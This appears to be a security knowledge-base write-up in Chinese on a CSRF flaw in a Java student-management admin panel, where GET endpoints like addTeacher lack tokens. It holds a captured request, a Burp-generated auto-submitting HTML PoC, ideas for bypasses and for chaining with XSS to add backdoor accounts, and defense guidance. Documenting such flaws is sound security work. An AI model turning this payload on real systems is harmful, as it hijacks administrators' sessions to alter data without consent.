---
id: web-generic-csrf-student-manage-admin-get-addteacher
title: 学生管理系统后台增删改为无 Token 的 GET 请求：Burp 生成 CSRF PoC 诱导管理员添加教师
type: scenario
domain: web
path: web/generic/csrf
technique: admin-get-endpoint-missing-csrf-token
tags:
- web
- csrf
- java
- servlet
- admin-panel
- get-method
- burp
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1065
  verified_at: '2026-12-11T12:51:08+08:00'
  notes: 已对照原文35张图核对：addTeacher为无Token GET请求，Burp复制为CSRF PoC、127.0.0.1托管后管理员浏览器触发成功新增0001/caigosec；已将全部接口的过度概括标注为原文实测单点
url: /docs/web/generic/csrf/web-generic-csrf-student-manage-admin-get-addteacher/
draft: false
kb_aliases:
- addTeacher CSRF
- 学生管理系统 CSRF
- 后台 GET 请求 CSRF
- Burp CSRF PoC
- 无 Token 后台操作
---

## 一句话结论

学生管理系统后台的增删改接口（原文实测添加教师 `/admin/addTeacher?teacherNo=&teacherName=&gender=`）为无 CSRF Token、无 Referer 校验的 GET 请求，攻击者用 Burp“复制为 CSRF PoC”生成自动提交页面，诱导已登录管理员访问即可以其会话静默新增教师账号；该缺陷可与前述后台 XSS 组合。

## 原理

- 后台鉴权只依赖 `JSESSIONID` 会话 Cookie，写操作 Servlet（以添加教师为例）直接读取请求参数（`request.getParameter`）执行数据库操作；按原文审计结论，代码中未发现一次性 CSRF Token，也未校验 `Referer/Origin` 或自定义头。
- 状态变更接口使用 GET 方法：浏览器在同站导航（如 `<img src>`、`<iframe src>`、顶层跳转）时按 SameSite=Lax 规则也会携带会话 Cookie 发出 GET 请求，服务端无法区分请求由后台页面还是外站发起。
- Burp 的“Copy as CSRF PoC”把抓到的请求（如 `GET /admin/addTeacher?teacherNo=0001&teacherName=caigosec&gender=1`）自动生成 HTML 表单，攻击者把页面托管在任意域名，受害者浏览器访问后自动向目标站点提交请求，目标站点用受害者 Cookie 完成操作。
- 危害：可代替管理员创建/修改/删除业务数据；若接口存在更危险的管理操作（重置密码、修改权限、上传），可进一步接管后台。

## 触发条件

- 后台写操作接口无 CSRF Token、无 Referer/Origin 校验，且接受简单 GET 请求（或可被 `_method`/form 转换）。
- 管理员已在同浏览器登录目标后台（会话 Cookie 未过期）。
- 目标站 Cookie 为 SameSite=None/Lax 或为默认（旧浏览器/未设置）时，跨站 GET 自动携带；`HttpOnly` 不影响 CSRF。
- 攻击者能诱导管理员访问 PoC 页面（钓鱼链接、水坑、组合 XSS）。

## 利用步骤

1. 登录后台，找到一个写操作（添加教师/学生/课程、删除记录），抓包确认其为 GET 且无 Token。
2. Burp 中右键该请求 → Copy as CSRF PoC，得到自动提交的 HTML 表单页面。
3. 将 PoC 页面托管在攻击者域名（或本地 `127.0.0.1` 验证），确认表单 action 指向目标后台完整 URL。
4. 在管理员已登录目标的浏览器中打开 PoC 页面（模拟受害者访问），观察请求是否携带管理员 Cookie 并成功执行。
5. 刷新后台列表确认数据被添加（如教师 `0001/caigosec` 出现在教师管理列表），必要时把 PoC 与反射/存储 XSS 组合提高成功率。

## PoC

抓到的后台写请求：

```http
GET /StudentManage/admin/addTeacher?teacherNo=0001&teacherName=caigosec&gender=1 HTTP/1.1
Host: target:8080
Cookie: JSESSIONID=<管理员会话>
```

Burp 生成的 CSRF PoC（托管后诱导管理员访问）：

```html
<html>
  <body>
    <form action="http://target:8080/StudentManage/admin/addTeacher">
      <input type="hidden" name="teacherNo" value="0001" />
      <input type="hidden" name="teacherName" value="caigosec" />
      <input type="hidden" name="gender" value="1" />
      <input type="submit" value="Submit request" />
    </form>
    <script>document.forms[0].submit();</script>
  </body>
</html>
```

说明：原文在本地用 127.0.0.1 托管 PoC 页面，管理员浏览器触发后教师列表新增 `0001/caigosec`，并指出可与 XSS 组合。

## 变体与关联

- 方法变体：POST 表单同样可自动提交；若只校验 Content-Type/自定义头，可用 `text/plain` 表单或 `fetch(no-cors)` 绕过。
- 同项目全部增删改接口（学生、课程、成绩、教师、账号管理）普遍缺少防护，可一次性收集成 CSRF 面板。
- 组合链：存储型 XSS + CSRF 可在管理员浏览器内自动执行受保护操作（如添加后门账号）。
- 关联：[[web-generic-csrf-missing-token-state-changing-endpoint]]（无 Token 状态变更接口的通用形态）；[[web-generic-csrf-pbcms-admin-user-add-no-token]]（后台新增管理员无 Token 同型）；[[web-generic-csrf-samesite-lax-bypass-method-override]]（GET/方法覆盖与 SameSite Lax 边界）。
- 边界：Cookie 设置 `SameSite=Strict` 且无顶层导航豁免时跨站 GET 不带 Cookie；服务端校验 Token/Referer/Origin 或改为幂等 POST+二次确认则失效。

## 检测与防御

- 所有状态变更接口加 CSRF Token（同步器模式或双提交 Cookie），并在服务端严格校验。
- 校验 `Origin`/`Referer` 与预期站点一致；敏感操作拒绝 GET，仅允许 POST/PUT 并校验 Content-Type。
- 会话 Cookie 设置 `SameSite=Lax/Strict`（注意 Lax 仍放行顶层 GET 导航，不能单独依赖）。
- 检测特征：外站 Referer/缺失 Referer 的写操作请求；短时间内管理员会话出现异常新增/删除记录；与 XSS 告警关联分析。
